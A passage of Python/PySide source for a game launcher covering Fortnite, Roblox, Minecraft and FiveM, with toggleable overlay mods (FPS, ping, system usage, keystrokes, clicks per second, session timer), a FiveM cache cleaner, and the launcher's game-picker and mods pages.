        layout = {"W": (70, 6, 48, 40), "A": (18, 52, 48, 40), "S": (70, 52, 48, 40), "D": (122, 52, 48, 40),
                  "SHIFT": (6, 98, 60, 40), "SPACE": (72, 98, 66, 40), "LMB": (144, 98, 46, 40)}
        labels = {"SHIFT": "Shift", "SPACE": "Space", "LMB": "LMB"}
        for key, (x, y, w, h) in layout.items():
            on = self.down.get(key, False)
            r = QRectF(x, y, w, h)
            p.setPen(QPen(QColor(ACCENT) if on else qc("#ffffff", .14), 1))
            p.setBrush(qc(ACCENT, .85) if on else qc("#0a0d16", .80))
            p.drawRoundedRect(r, 9, 9)
            p.setPen(QColor(ON_ACCENT) if on else QColor("#e8edf7"))
            p.drawText(r, Qt.AlignCenter, labels.get(key, key))


class ModRuntime(QObject):
    
    GIVE_UP_SECONDS = 300            

    def __init__(self, parent=None):
        super().__init__(parent)
        self.game: str | None = None
        self.enabled: set[str] = set()
        self.hud, self.keys = StatsOverlay(), KeysOverlay()
        self._proc = None
        self._fps: PresentMonReader | None = None
        self._boosted = None
        self._metrics: dict[str, float | None] = {"ping": None, "gpu": None}
        self._clicks: list[float] = []
        self._lmb_prev = False
        self._stop_sampler = threading.Event()
        self._tick_timer = QTimer(self)
        self._tick_timer.setInterval(500)
        self._tick_timer.timeout.connect(self._tick)
        self._key_timer = QTimer(self)
        self._key_timer.setInterval(25)
        self._key_timer.timeout.connect(self._poll_keys)
        self.key_source = key_is_down       

    @property
    def running(self) -> bool:
        return self.game is not None

    def prepare(self, game: str, enabled: list[str]) -> str:
        
        if game == "FiveM" and "cache_cleaner" in enabled:
            base = Path(os.environ.get("LOCALAPPDATA", Path.home() / "AppData" / "Local")) / "FiveM" / "FiveM.app" / "data"
            cleared = 0
            for name in ("server-cache", "server-cache-priv"):
                folder = base / name
                if folder.is_dir():
                    shutil.rmtree(folder, ignore_errors=True)
                    cleared += 1
            return "Server cache cleared." if cleared else ""
        return ""

    def start(self, game: str, enabled: list[str]) -> None:
        self.stop()
        self.game, self.enabled = game, set(enabled)
        self._t_start = time.monotonic()
        self._t_game: float | None = None
        self._proc = None
        self._stop_sampler.clear()
        threading.Thread(target=self._sample, daemon=True).start()
        self._tick_timer.start()
        self._tick()

    def update(self, game: str, enabled: list[str]) -> None:
        if self.game == game:
            self.enabled = set(enabled)
            self._tick()

    def stop(self) -> None:
        self._tick_timer.stop()
        self._key_timer.stop()
        self._stop_sampler.set()
        if self._fps:
            self._fps.stop()
        self._fps = None
        self.hud.hide()
        self.keys.hide()
        self.game = None
        self._proc = None
        self._boosted = None

    
    def _sample(self) -> None:
        while not self._stop_sampler.is_set():
            game = self.game
            if game and ({"ping_overlay"} & self.enabled):
                self._metrics["ping"] = tcp_latency_ms(GAME_PING_HOSTS[game])
            if "system_monitor" in self.enabled:
                self._metrics["gpu"] = gpu_usage_percent()
            self._stop_sampler.wait(2.0)

    def _poll_keys(self) -> None:
        down = {k: self.key_source(vk) for k, vk in _VK.items()}
        if "keystrokes" in self.enabled:
            self.keys.set_down(down)
        lmb = down["LMB"]
        now = time.monotonic()
        if lmb and not self._lmb_prev:
            self._clicks.append(now)
        self._lmb_prev = lmb
        self._clicks = [t for t in self._clicks if now - t <= 1.0]

    def _tick(self) -> None:
        if not self.game:
            return
        now = time.monotonic()
        if self._proc is None:
            self._proc = find_game_process(self.game)
            if self._proc is not None:
                self._t_game = now
        elif not self._proc.is_running():
            self.stop()
            return
        if self._proc is None and now - self._t_start > self.GIVE_UP_SECONDS:
            self.stop()
            return
        if self._proc is not None:
            self._on_game_found()
        want_keys = bool({"keystrokes", "cps_counter"} & self.enabled)
        if want_keys and not self._key_timer.isActive():
            self._key_timer.start()
        elif not want_keys:
            self._key_timer.stop()
        if "keystrokes" in self.enabled:
            self.keys.place()
            self.keys.show()
        else:
            self.keys.hide()
        rows = self._rows(now)
        if rows:
            self.hud.set_rows(rows)
            self.hud.show()
        else:
            self.hud.hide()

    def _on_game_found(self) -> None:
        if "performance_boost" in self.enabled and self._boosted != self._proc.pid and psutil is not None:
            self._boosted = self._proc.pid
            try:
                if sys.platform.startswith("win"):
                    self._proc.nice(psutil.HIGH_PRIORITY_CLASS)
            except (psutil.Error, OSError):
                pass                                  
        if "fps_overlay" in self.enabled and self._fps is None:
            exe = find_presentmon()
            self._fps = PresentMonReader(exe, self._proc.name()) if exe else False
        elif "fps_overlay" not in self.enabled and self._fps:
            self._fps.stop()
            self._fps = None

    def _rows(self, now: float) -> list[tuple[str, str]]:
        rows = []
        if "fps_overlay" in self.enabled:
            fps = self._fps.fps if self._fps else None
            rows.append(("FPS", f"{fps:.0f}" if fps else "-"))
        if "ping_overlay" in self.enabled:
            ping = self._metrics["ping"]
            rows.append(("PING", f"{ping:.0f} ms" if ping is not None else "-"))
        if "system_monitor" in self.enabled:
            if psutil is not None:
                rows.append(("CPU", f"{psutil.cpu_percent(None):.0f}%"))
            gpu = self._metrics["gpu"]
            if gpu is not None:
                rows.append(("GPU", f"{gpu:.0f}%"))
            if psutil is not None:
                rows.append(("RAM", f"{psutil.virtual_memory().percent:.0f}%"))
        if "cps_counter" in self.enabled:
            rows.append(("CPS", str(len(self._clicks))))
        if "session_timer" in self.enabled:
            secs = int(now - (self._t_game or self._t_start))
            rows.append(("TIME", f"{secs // 3600}:{secs % 3600 // 60:02d}:{secs % 60:02d}"))
        return rows


class GameHero(QWidget):
    
    def __init__(self, game: str):
        super().__init__()
        self.game = game
        self.setMinimumHeight(260)
        self.setAttribute(Qt.WA_StyledBackground, True)

    def paintEvent(self, event):
        meta = GAME_META[self.game]
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect())
        clip = QPainterPath()
        clip.addRoundedRect(r.adjusted(.5, .5, -.5, -.5), 17, 17)
        p.setClipPath(clip)
        g = QLinearGradient(r.topLeft(), r.bottomRight())
        g.setColorAt(0, QColor("#101a2a"))
        g.setColorAt(1, QColor("#171b2c"))
        p.fillRect(r, g)
        banner = game_pixmap(self.game, "banner")
        if banner is not None:
            draw_cover(p, banner, r, GAME_ART[self.game]["banner_focus"])
            shade = QLinearGradient(r.left(), 0, r.right(), 0)            
            shade.setColorAt(0.0, QColor(9, 12, 21, 242))
            shade.setColorAt(0.5, QColor(9, 12, 21, 170))
            shade.setColorAt(1.0, QColor(9, 12, 21, 40))
            p.fillRect(r, shade)
            floor = QLinearGradient(0, r.top(), 0, r.bottom())
            floor.setColorAt(0.55, QColor(9, 12, 21, 0))
            floor.setColorAt(1.0, QColor(9, 12, 21, 150))
            p.fillRect(r, floor)
            p.setClipping(False)
            p.setPen(QPen(qc("#ffffff", .10), 1))
            p.setBrush(Qt.NoBrush)
            p.drawRoundedRect(r.adjusted(.5, .5, -.5, -.5), 17, 17)
            return
        glow = QRadialGradient(QPointF(r.width() * .82, r.height() * .52), r.width() * .52)
        glow.setColorAt(0, qc(meta["accent"], .35))
        glow.setColorAt(1, qc(meta["accent"], 0))
        p.fillRect(r, glow)
        glow2 = QRadialGradient(QPointF(r.width() * .56, r.height() * 1.2), r.width() * .48)
        glow2.setColorAt(0, qc(meta["secondary"], .16))
        glow2.setColorAt(1, qc(meta["secondary"], 0))
        p.fillRect(r, glow2)
        
        p.setPen(QPen(qc(meta["accent"], .18), 1.2))
        if self.game == "Minecraft":
            for i in range(5):
                x = r.width() * .68 + i * 32
                p.drawRect(QRectF(x, r.height() * .42 - i * 9, 30, 30))
        elif self.game == "Fortnite":
            for i in range(4):
                x = r.width() * .72 + i * 34
                p.drawLine(QPointF(x, r.height() * .18), QPointF(x - 55, r.height() * .84))
                p.drawLine(QPointF(x, r.height() * .18), QPointF(x + 35, r.height() * .84))
        elif self.game == "Roblox":
            p.save()
            p.translate(r.width() * .82, r.height() * .5)
            p.rotate(22)
            p.setBrush(qc(meta["accent"], .13))
            p.drawRoundedRect(QRectF(-55, -55, 110, 110), 15, 15)
            p.setBrush(qc(meta["accent"], .7))
            p.drawRoundedRect(QRectF(-18, -18, 36, 36), 5, 5)
            p.restore()
        else:
            p.drawArc(QRectF(r.width() * .68, r.height() * .1, 190, 190), 20 * 16, 285 * 16)
            p.drawArc(QRectF(r.width() * .73, r.height() * .2, 150, 150), 200 * 16, 260 * 16)
        p.setClipping(False)
        p.setPen(QPen(qc("#ffffff", .08), 1))
        p.setBrush(Qt.NoBrush)
        p.drawRoundedRect(r.adjusted(.5, .5, -.5, -.5), 17, 17)


class GameLogo(QWidget):
    
    def __init__(self, game: str, size: int = 116):
        super().__init__()
        self.game = game
        self.setFixedSize(size, size)

    def paintEvent(self, e):
        p = QPainter(self)
        paint_game_logo(p, self.game, QRectF(self.rect()).adjusted(.5, .5, -.5, -.5))


class GameCard(QWidget):
    
    clicked = Signal(str)

    def __init__(self, game: str):
        super().__init__()
        self.game = game
        self._lift, self._mods_on = 0.0, 0
        self._installed: bool | None = None
        self.setCursor(Qt.PointingHandCursor)
        self.setFocusPolicy(Qt.StrongFocus)
        self.setMinimumSize(150, 300)
        self.setSizePolicy(QSizePolicy.Expanding, QSizePolicy.Expanding)
        self._anim = QPropertyAnimation(self, b"lift", self)
        self._anim.setDuration(200)
        self._anim.setEasingCurve(QEasingCurve.OutCubic)

    def _get(self) -> float:
        return self._lift

    def _set(self, v: float) -> None:
        self._lift = v
        self.update()

    lift = Property(float, _get, _set)

    def set_mods_on(self, n: int) -> None:
        self._mods_on = n
        self.update()

    def set_installed(self, installed: bool) -> None:
        self._installed = installed
        self.update()

    def _animate(self, end: float) -> None:
        self._anim.stop()
        self._anim.setEndValue(end)
        self._anim.start()

    def enterEvent(self, e):
        self._animate(1.0)

    def leaveEvent(self, e):
        self._animate(0.0)

    def focusInEvent(self, e):
        super().focusInEvent(e)
        self.update()

    def focusOutEvent(self, e):
        super().focusOutEvent(e)
        self.update()

    def mouseReleaseEvent(self, e):
        if e.button() == Qt.LeftButton and self.rect().contains(e.position().toPoint()):
            self.clicked.emit(self.game)

    def keyPressEvent(self, e):
        if e.key() in (Qt.Key_Return, Qt.Key_Enter, Qt.Key_Space):
            self.clicked.emit(self.game)
        else:
            super().keyPressEvent(e)

    def paintEvent(self, e):
        meta, t = GAME_META[self.game], self._lift
        accent = meta["accent"]
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect()).adjusted(12, 14, -12, -10).translated(0, -6 * t)
        p.setPen(Qt.NoPen)
        for i in range(8):                                           
            p.setBrush(qc(accent, (0.04 + 0.08 * t) * (1 - i / 8)))
            d = i * 1.3
            p.drawRoundedRect(r.adjusted(-d, -d, d, d), 18 + d, 18 + d)
        path = QPainterPath()
        path.addRoundedRect(r, 18, 18)
        p.setClipPath(path)
        p.fillRect(r, QColor("#0d111c"))
        art = game_pixmap(self.game, "card")
        if art is not None:
            draw_cover(p, art, r, GAME_ART[self.game]["card_focus"], 1.0 + 0.06 * t)
        else:
            g = QLinearGradient(r.topLeft(), r.bottomRight())
            g.setColorAt(0, qc(accent, .35))
            g.setColorAt(1, qc(meta["secondary"], .12))
            p.fillRect(r, g)
        shade = QLinearGradient(0, r.top(), 0, r.bottom())
        shade.setColorAt(0.0, QColor(8, 10, 18, 40))
        shade.setColorAt(0.42, QColor(8, 10, 18, 0))
        shade.setColorAt(0.74, QColor(8, 10, 18, 190))
        shade.setColorAt(1.0, QColor(8, 10, 18, 245))
        p.fillRect(r, shade)
        p.setClipping(False)

        pad = 16
        logo = QRectF(r.left() + pad, r.bottom() - 70 - 12 - 48, 48, 48)
        paint_game_logo(p, self.game, logo)
        f = QFont(self.font())
        f.setPixelSize(21)
        f.setWeight(QFont.Bold)
        p.setFont(f)
        p.setPen(QColor("#ffffff"))
        p.drawText(QRectF(r.left() + pad, r.bottom() - 70, r.width() - 2 * pad, 28), Qt.AlignLeft | Qt.AlignVCenter,
                   self.game)
        f.setPixelSize(12)
        f.setWeight(QFont.Normal)
        p.setFont(f)
        p.setPen(QColor(TEXT_MUTED))
        text = QFontMetrics(f).elidedText(meta["detail"], Qt.ElideRight, int(r.width() - 2 * pad))
        p.drawText(QRectF(r.left() + pad, r.bottom() - 40, r.width() - 2 * pad, 20), Qt.AlignLeft | Qt.AlignVCenter, text)

        if self._mods_on:                                            
            f.setPixelSize(10)
            f.setWeight(QFont.Bold)
            f.setLetterSpacing(QFont.AbsoluteSpacing, 1.0)
            p.setFont(f)
            label_text = f"{self._mods_on} MOD{'S' if self._mods_on != 1 else ''} ON"
            w = QFontMetrics(f).horizontalAdvance(label_text) + 22
            pill = QRectF(r.left() + 12, r.top() + 12 + (28 if self._installed is not None else 0), w, 22)
            p.setPen(QPen(qc(accent, .55), 1))
            p.setBrush(qc("#080a12", .62))
            p.drawRoundedRect(pill, 11, 11)
            p.setPen(QColor(accent))
            p.drawText(pill, Qt.AlignCenter, label_text)

        if self._installed is not None:                              
            f.setPixelSize(10)
            f.setWeight(QFont.Bold)
            f.setLetterSpacing(QFont.AbsoluteSpacing, 1.0)
            p.setFont(f)
            text = "READY" if self._installed else "NOT FOUND"
            w = QFontMetrics(f).horizontalAdvance(text) + 34
            pill = QRectF(r.left() + 12, r.top() + 12, w, 22)
            dot = QColor(ACCENT) if self._installed else QColor("#f5b84b")
            p.setPen(QPen(qc("#ffffff", .14), 1))
            p.setBrush(qc("#080a12", .62))
            p.drawRoundedRect(pill, 11, 11)
            p.setPen(Qt.NoPen)
            p.setBrush(dot)
            p.drawEllipse(QPointF(pill.left() + 13, pill.center().y()), 3.2, 3.2)
            p.setPen(QColor("#e8edf7"))
            p.drawText(QRectF(pill.left() + 22, pill.top(), pill.width() - 24, pill.height()), Qt.AlignVCenter | Qt.AlignLeft, text)

        p.setBrush(Qt.NoBrush)
        if self.hasFocus():
            p.setPen(QPen(QColor(accent), 2))
        else:
            border = QColor(accent)
            border.setAlphaF(0.10 + 0.70 * t)
            p.setPen(QPen(border if t > 0 else qc("#ffffff", .10), 1.4))
        p.drawRoundedRect(r.adjusted(.7, .7, -.7, -.7), 18, 18)


class GamePicker(QWidget):
    
    selected = Signal(str)

    def __init__(self, games: tuple[str, ...]):
        super().__init__()
        self.setAttribute(Qt.WA_StyledBackground, True)
        self.setObjectName("plainPage")
        self.setStyleSheet("QWidget#plainPage { background: transparent; }")
        lay = QVBoxLayout(self)
        lay.setContentsMargins(28, 6, 28, 22)
        lay.setSpacing(4)
        lay.addWidget(label("YOUR GAMES", "eyebrow"))
        self.greeting = label("Welcome back", "h1")
        self.greeting.setStyleSheet("font-size:30px; font-weight:800;")
        lay.addWidget(self.greeting)
        lay.addWidget(label("Pick a game to play it and switch its mods on or off.", "muted"))
        lay.addSpacing(8)
        row = QHBoxLayout()
        row.setContentsMargins(0, 0, 0, 0)
        row.setSpacing(4)
        self.cards = {}
        for game in games:
            c = GameCard(game)
            c.clicked.connect(self.selected)
            self.cards[game] = c
            row.addWidget(c, 1)
        lay.addLayout(row, 1)
        self.refresh()

    def set_account(self, name: str) -> None:
        self.greeting.setText(f"Welcome back, {name}" if name else "Welcome back")

    def refresh(self) -> None:
        for game, c in self.cards.items():
            c.set_mods_on(sum(mod_states(game).values()))

    def set_installed(self, game: str, installed: bool) -> None:
        self.cards[game].set_installed(installed)


class GameModRow(QFrame):
    toggled = Signal(str, bool)

    def __init__(self, mod: dict, enabled: bool, accent: str):
        super().__init__()
        self.setObjectName("row")
        self.setFixedHeight(62)
        lay = QHBoxLayout(self)
        lay.setContentsMargins(14, 0, 16, 0)
        lay.setSpacing(14)
        lay.addWidget(IconTile(mod["icon"], 38, accent))
        col = QVBoxLayout()
        col.setSpacing(1)
        col.addStretch(1)
        col.addWidget(label(mod["name"], "h3"))
        col.addWidget(label(mod["desc"], "dim"))
        col.addStretch(1)
        lay.addLayout(col, 1)
        lay.addWidget(label(mod["kind"].upper(), "chip" if mod["kind"] == "performance" else "chipNeutral"),
                      0, Qt.AlignVCenter)
        self.mod_id = mod["id"]
        self.toggle = Toggle(enabled)
        self.toggle.toggled.connect(lambda on, i=mod["id"]: self.toggled.emit(i, on))
        lay.addWidget(self.toggle)

    def set_enabled(self, on: bool) -> None:
        
        if self.toggle.isChecked() != on:
            self.toggle.setChecked(on)


class GamePage(ScrollPage):
    play_requested = Signal(str)
    mods_changed = Signal()
    location_changed = Signal(str)
    detection_changed = Signal(str, bool)

    def __init__(self, game: str, parent=None):
        super().__init__()
        self.game = game
        self._installed = False
        self._detail = ""
        self._task = None
        self.setAttribute(Qt.WA_StyledBackground, True)
        self.setStyleSheet("QScrollArea { background: transparent; }")
        outer = self.lay
        outer.setContentsMargins(28, 4, 28, 26)
        outer.setSpacing(16)

        hero = GameHero(game)
        hl = QHBoxLayout(hero)
        hl.setContentsMargins(30, 25, 28, 24)
        hl.setSpacing(20)
        left = QVBoxLayout()
        left.setSpacing(5)
        meta = GAME_META[game]
        eyebrow = label(meta["tag"], "eyebrow")
        eyebrow.setStyleSheet(f"color:{meta['accent']};")
        left.addWidget(eyebrow)
        title = label(game, "h1")
        title.setStyleSheet("font-size:36px; font-weight:800;")
        left.addWidget(title)
        subtitle = label(meta["subtitle"], "h3")
        subtitle.setStyleSheet("font-size:16px;")
        left.addWidget(subtitle)
        left.addWidget(label(meta["description"], "muted", wrap=True))
        left.addStretch(1)
        self.status = label("Checking installation…", "dim")
        left.addWidget(self.status)
        self.play = PlayButton("PLAY", "START GAME")
        self.play.setFixedSize(218, 68)
        self.play.clicked.connect(lambda: self.play_requested.emit(self.game))
        hl.addLayout(left, 1)
        right = QVBoxLayout()
        right.addStretch(1)
        right.addWidget(GameLogo(game, 116), 0, Qt.AlignRight)
        right.addStretch(1)
        right.addWidget(self.play, 0, Qt.AlignRight)
        hl.addLayout(right)
        outer.addWidget(hero)

        outer.addWidget(self._build_mods_card(meta["accent"]))

        lower = QHBoxLayout()
        lower.setSpacing(16)
        info = card()
        il = QVBoxLayout(info)
        il.setContentsMargins(20, 18, 20, 18)
        il.setSpacing(8)
        ihead = QHBoxLayout()
        ihead.addWidget(label("INSTALLATION", "eyebrow"))
        ihead.addStretch(1)
        self.mode_chip = label("AUTO", "chipNeutral")
        ihead.addWidget(self.mode_chip, 0, Qt.AlignVCenter)
        il.addLayout(ihead)
        row = QHBoxLayout()
        row.addWidget(IconTile("shield", 38, meta["accent"]))
        col = QVBoxLayout()
        col.setSpacing(2)
        col.addWidget(label("Game status", "h3"))
        self.install_value = label("Checking…", "muted")
        col.addWidget(self.install_value)
        row.addLayout(col, 1)
        self.refresh = button("Auto-scan", "secondary", "refresh")
        self.refresh.setToolTip("Search the usual install locations (clears a folder you picked manually)")
        self.refresh.clicked.connect(self.use_auto)
        self.locate = button("Locate…", "secondary", "folder")
        self.locate.setToolTip("Pick the game's folder yourself")
        self.locate.clicked.connect(self.choose_folder)
        row.addWidget(self.locate)
        row.addWidget(self.refresh)
        il.addLayout(row)
        il.addWidget(divider())
        self.path_value = label(meta["detail"], "dim", wrap=True)
        self.path_value.setTextInteractionFlags(Qt.TextSelectableByMouse)
        il.addWidget(self.path_value)
        lower.addWidget(info, 3)

        feature = card()
        fl = QVBoxLayout(feature)
        fl.setContentsMargins(20, 18, 20, 18)
        fl.setSpacing(8)
        fl.addWidget(label("QUICK INFO", "eyebrow"))
        fl.addWidget(label({
            "Fortnite": "Updates and account sign-in are managed by Epic Games Launcher.",
            "Roblox": "The installed Player client opens directly. Roblox handles experience updates.",
            "Minecraft": "Select Java or Bedrock and your preferred profile in Minecraft Launcher.",
            "FiveM": "A valid GTA V installation is required before the FiveM client can start.",
        }[game], "muted", wrap=True))
        fl.addStretch(1)
        self.version_value = label({
            "Fortnite": "Version  ·  Managed by Epic",
            "Roblox": "Version  ·  Managed by Roblox",
            "Minecraft": "Version  ·  Select in launcher",
            "FiveM": "Version  ·  Managed by FiveM",
        }[game], "dim")
        fl.addWidget(self.version_value)
        lower.addWidget(feature, 2)
        outer.addLayout(lower)
        outer.addStretch(1)
        self.refresh_status()

    def _build_mods_card(self, accent: str) -> QFrame:
        frame = card()
        v = QVBoxLayout(frame)
        v.setContentsMargins(20, 18, 20, 18)
        v.setSpacing(10)
        head = QHBoxLayout()
        head.addWidget(label("MODS", "eyebrow"))
        head.addStretch(1)
        self.mods_count = label("", "chipNeutral")
        head.addWidget(self.mods_count, 0, Qt.AlignVCenter)
        v.addLayout(head)
        v.addWidget(label("Switch overlays and performance tweaks on or off for this game.", "muted"))
        states = mod_states(self.game)
        self.mod_rows = []
        for mod in game_mods(self.game):
            row = GameModRow(mod, states[mod["id"]], accent)
            row.toggled.connect(self._on_mod_toggled)
            self.mod_rows.append(row)
            v.addWidget(row)
        self._update_mods_count()
        return frame

    def enabled_mods(self) -> list[str]:
        
        return [mod_id for mod_id, on in mod_states(self.game).items() if on]

    def sync_mods(self) -> None:
        
        states = mod_states(self.game)
        for row in self.mod_rows:
            row.set_enabled(states[row.mod_id])
        self._update_mods_count()

    def _update_mods_count(self) -> None:
        self.mods_count.setText(f"{len(self.enabled_mods())} of {len(game_mods(self.game))} enabled")

    def _on_mod_toggled(self, mod_id: str, on: bool) -> None:
        set_mod_enabled(self.game, mod_id, on)
        self._update_mods_count()
        self.mods_changed.emit()

    def use_auto(self) -> None:
        if game_path_get(self.game) is not None:
            game_path_set(self.game, None)
            self.location_changed.emit(self.game)
        self.refresh_status()

    def choose_folder(self) -> None:
        start = game_path_get(self.game) or Path.home()
        folder = QFileDialog.getExistingDirectory(self, f"Select your {self.game} folder", str(start))
        if folder:
            self.set_manual_folder(Path(folder))

    def set_manual_folder(self, folder: Path) -> bool:
        if find_game_exe(self.game, folder) is None:
            self.status.setText(f"{GAME_EXES[self.game][0]} was not found there. "
                                f"Select {GAME_FOLDER_HINT[self.game]}.")
            return False
        game_path_set(self.game, folder)
        self.location_changed.emit(self.game)
        self.refresh_status()
        return True

    def refresh_status(self):
        self.refresh.setEnabled(False)
        self.locate.setEnabled(False)
        self.status.setText("Checking installation…")
        self.install_value.setText("Scanning common install locations")
        task = GameTask(self.game, parent=self)
        task.detected.connect(self._on_detected)
        task.failed.connect(self._on_failed)
        task.finished.connect(lambda: (self.refresh.setEnabled(True), self.locate.setEnabled(True)))
        self._task = task
        task.start()

    def _on_detected(self, game: str, installed: bool, detail: str, message: str):
        self._installed, self._detail = installed, detail
        self.mode_chip.setText("MANUAL" if game_path_get(game) else "AUTO")
        self.detection_changed.emit(game, installed)
        self.install_value.setText("Installed" if installed else "Not detected")
        self.install_value.setStyleSheet(f"color:{GAME_META[game]['accent'] if installed else DANGER}; font-weight:650;")
        self.status.setText(message)
        self.path_value.setText(detail if detail else GAME_META[game]["detail"])
        self.play.setEnabled(installed)
        self.play.setSub("READY TO LAUNCH" if installed else "NOT INSTALLED")

    def _on_failed(self, game: str, message: str):
        self._installed = False
        self.install_value.setText("Could not verify")
        self.status.setText(message)
        self.play.setEnabled(False)
        self.play.setSub("UNAVAILABLE")


class MultiGamePage(QWidget):
    
    play_requested = Signal(str)
    GAMES = ("Fortnite", "Roblox", "Minecraft", "FiveM")

    def __init__(self, mod_count: int, parent=None):
        super().__init__(parent)
        self.setObjectName("plainPage")
        self.setStyleSheet("QWidget#plainPage { background: transparent; }")
        outer = QVBoxLayout(self)
        outer.setContentsMargins(0, 0, 0, 0)
        outer.setSpacing(0)
        self.view = FadeStack()                      
        outer.addWidget(self.view)
        self.picker = GamePicker(self.GAMES)
        self.picker.selected.connect(self.open_game)
        self.view.addWidget(self.picker)

        games_view = QWidget()
        root = QVBoxLayout(games_view)
        root.setContentsMargins(0, 0, 0, 0)
        root.setSpacing(0)
        nav_wrap = QWidget()
        nav_wrap.setStyleSheet(f"background:{BG}; border-bottom:1px solid {BORDER};")
        nav = QHBoxLayout(nav_wrap)
        nav.setContentsMargins(28, 4, 28, 12)
        nav.setSpacing(8)
        back = QPushButton("\u2039  All games")
        back.setCursor(Qt.PointingHandCursor)
        back.setFixedSize(108, 42)
        back.setSizePolicy(QSizePolicy.Fixed, QSizePolicy.Fixed)
        back.setStyleSheet(
            f"QPushButton{{background:{SURFACE_2}; color:{TEXT}; border:1px solid {BORDER}; border-radius:10px;"
            f"min-height:0px; min-width:0px; padding:0px; font-weight:600;}}"
            f"QPushButton:hover{{border-color:{BORDER_STRONG};}}")
        back.clicked.connect(self.show_picker)
        nav.addWidget(back)
        nav.addSpacing(12)
        self.tabs = QButtonGroup(self)
        self.tabs.setExclusive(True)
        self.stack = FadeStack()
        self.game_pages = {}
        for index, game in enumerate(self.GAMES):
            tab = NavButton("play" if index == 0 else "cube", game)
            tab.setFixedSize(132, 42)
            self.tabs.addButton(tab, index)
            nav.addWidget(tab)
            page = GamePage(game)
            page.play_requested.connect(self.play_requested)
            page.mods_changed.connect(self.picker.refresh)
            page.detection_changed.connect(self.picker.set_installed)
            self.game_pages[game] = page
            self.stack.addWidget(page)
        nav.addStretch(1)
        root.addWidget(nav_wrap)
        root.addWidget(self.stack, 1)
        self.view.addWidget(games_view)
        self.tabs.idClicked.connect(self._switch)
        self.tabs.button(0).setChecked(True)

    def _switch(self, index: int):
        self.stack.fade_to(index)

    def open_game(self, game: str) -> None:
        index = self.GAMES.index(game)
        self.tabs.button(index).setChecked(True)
        self.stack.setCurrentIndex(index)
        self.view.fade_to(1)

    def show_picker(self) -> None:
        self.picker.refresh()
        self.view.fade_to(0)

    def set_account(self, name: str) -> None:
        self.picker.set_account(name)


class ModRow(QFrame):
    def __init__(self, name: str, desc: str, version: str, required: bool):
        super().__init__()
        self.name, self.desc = name, desc
        self.setObjectName("row")
        self.setFixedHeight(66)
        lay = QHBoxLayout(self)
        lay.setContentsMargins(14, 0, 16, 0)
        lay.setSpacing(14)
        lay.addWidget(ModTile(name))
        col = QVBoxLayout()
        col.setSpacing(1)
        col.addStretch(1)
        col.addWidget(label(name, "h3"))
        col.addWidget(label(desc, "dim"))
        col.addStretch(1)
        lay.addLayout(col, 1)
        if version:
            lay.addWidget(label(f"v{version}", "dim"), 0, Qt.AlignVCenter)
        if required:
            lay.addWidget(label("REQUIRED", "chipNeutral"), 0, Qt.AlignVCenter)
        self.toggle = Toggle(True)
        self.toggle.setEnabled(not required)                     
        lay.addWidget(self.toggle)


def page_header(title: str, subtitle: str) -> QVBoxLayout:
    v = QVBoxLayout()
    v.setSpacing(3)
    v.addWidget(label(title, "h2"))
    v.addWidget(label(subtitle, "muted"))
    return v


class ModsPage(ScrollPage):
    
    mod_toggled = Signal(str)               

    def __init__(self, mods: list[tuple[str, str, str, bool]]):
        super().__init__()
        self.lay.addLayout(page_header("Mods", "Overlays and tweaks for each game. They start with the game."))
        bar = QHBoxLayout()
        bar.setSpacing(10)
        seg = QWidget()
        seg.setStyleSheet(
            f"QPushButton{{background:transparent; color:{TEXT_MUTED}; border:1px solid {BORDER};"
            f"border-radius:16px; padding:0 16px; min-height:0px; height:32px; font-weight:600;}}"
            f"QPushButton:hover{{color:{TEXT}; border-color:{BORDER_STRONG}; background:transparent;}}"
            f"QPushButton:checked{{background:rgba(61,220,151,0.12); color:{ACCENT}; border:1px solid rgba(61,220,151,0.35);}}")
        sl = QHBoxLayout(seg)
        sl.setContentsMargins(0, 0, 0, 0)
        sl.setSpacing(8)
        self.group = QButtonGroup(self)
        self.group.setExclusive(True)
        self.games = tuple(GAME_META)
        for i, game in enumerate(self.games):
            b = QPushButton(game)
            b.setCheckable(True)
            b.setCursor(Qt.PointingHandCursor)
            b.setFixedHeight(32)
            self.group.addButton(b, i)
            sl.addWidget(b)
        bar.addWidget(seg)
        bar.addStretch(1)
        self.count = label("", "chipNeutral")
        bar.addWidget(self.count, 0, Qt.AlignVCenter)
        self.search = QLineEdit()
        self.search.setPlaceholderText("Search mods…")
        self.search.setFixedWidth(210)
        self.search.addAction(icon_qicon("search", 18, TEXT_DIM), QLineEdit.LeadingPosition)
        self.search.textChanged.connect(self._filter)
        bar.addWidget(self.search)
        self.lay.addLayout(bar)

        self.cards: dict[str, QFrame] = {}
        self.rows: dict[str, list[GameModRow]] = {}
        for game in self.games:
            c = card()
            cl = QVBoxLayout(c)
            cl.setContentsMargins(8, 8, 8, 8)
            cl.setSpacing(2)
            states = mod_states(game)
            self.rows[game] = []
            for mod in game_mods(game):
                row = GameModRow(mod, states[mod["id"]], GAME_META[game]["accent"])
                row.toggled.connect(lambda mod_id, on, g=game: self._toggled(g, mod_id, on))
                self.rows[game].append(row)
                cl.addWidget(row)
            self.cards[game] = c
            self.lay.addWidget(c)
        self.empty = label("No mods match your search.", "muted")
        self.empty.setAlignment(Qt.AlignCenter)
        self.empty.setMinimumHeight(80)
        self.lay.addWidget(self.empty)

        self.pack = QWidget()                              
        pv = QVBoxLayout(self.pack)
        pv.setContentsMargins(0, 8, 0, 0)
        pv.setSpacing(10)
        self._pack_count = len(mods)
        cap = label(f"INSTALLED MODPACK  ·  {len(mods)}", "dim")
        cap.setContentsMargins(4, 0, 0, 0)
        pv.addWidget(cap)
        pc = card()
        pl = QVBoxLayout(pc)
        pl.setContentsMargins(8, 8, 8, 8)
        pl.setSpacing(2)
        for m in mods:
            pl.addWidget(ModRow(*m))
        pv.addWidget(pc)
        pv.addWidget(label("Required mods keep the modpack working and can't be turned off.", "dim"))
        self.lay.addWidget(self.pack)
        self.lay.addStretch(1)
        self.group.idClicked.connect(lambda i: self.select(self.games[i]))
        self.group.button(0).setChecked(True)
        self.select(self.games[0])

    def select(self, game: str) -> None:
        self.current = game
        for g, c in self.cards.items():
            c.setVisible(g == game)
        self.pack.setVisible(game == "Minecraft" and self._pack_count > 0)
        self._filter(self.search.text())
        self._update_count()

    def _update_count(self) -> None:
        rows = self.rows[self.current]
        self.count.setText(f"{sum(r.toggle.isChecked() for r in rows)} of {len(rows)} enabled")

    def _filter(self, text: str) -> None:
        q = text.strip().lower()
